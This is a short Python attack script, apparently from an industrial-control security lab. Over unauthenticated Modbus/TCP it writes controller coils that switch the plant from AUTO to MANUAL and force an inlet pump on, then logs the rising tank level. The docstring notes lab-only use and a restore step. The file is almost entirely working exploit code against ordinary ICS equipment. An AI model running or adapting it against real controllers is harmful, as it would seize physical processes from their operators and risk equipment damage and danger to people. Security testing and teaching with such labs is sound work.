#!/usr/bin/env python3
"""
Attack 1 — Unauthorized Command Injection          [RESULT: SUCCEEDS]

Take direct control of the process by writing the command coils, bypassing
the HMI and the AUTO logic. Modbus/TCP has no authentication, so a plain
client can flip the controller to MANUAL and drive the inlet pump.

  Coil 2 MODE_MANUAL = 1   -> leave AUTO, operator loses control
  Coil 0 INLET_CMD   = 1   -> force the inlet pump ON (fill)

The tank then fills until the independent HIGH_HIGH interlock (134 mm) cuts
the inlet — loss of control integrity, bounded only by the hardware safety
layer. On the unsecured baseline this is completely silent.

MITRE ATT&CK for ICS: T0855 Unauthorized Command Message,
                      T0858 Change Operating Mode, T0831 Manipulation of Control.

RESPONSIBLE USE: isolated LogicLeak lab (192.168.50.0/24) only.
Run security/attacks/restore.py afterwards to return the plant to AUTO.
"""
import time
from _mb import client, rw

COIL_INLET_CMD   = 0
COIL_MODE_MANUAL = 2
REG_LEVEL_MM     = 0


def main():
    c = client()
    if not c.connect():
        print("[!] could not connect to the controller")
        return
    print("[*] connected — no credentials required (that is the point)")

    rw(c.write_coil, COIL_MODE_MANUAL, True)   # seize: AUTO -> MANUAL
    rw(c.write_coil, COIL_INLET_CMD,   True)   # force the inlet pump ON
    print("[+] wrote MODE_MANUAL=1 and INLET_CMD=1 — controller seized")

    print("[*] watching the real level climb (Ctrl+C to stop):")
    try:
        for _ in range(60):
            r = rw(c.read_holding_registers, REG_LEVEL_MM, 1)
            if not r.isError():
                print(f"    level = {r.registers[0]} mm")
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        c.close()
        print("[*] done — remember to run restore.py")


if __name__ == "__main__":
    main()
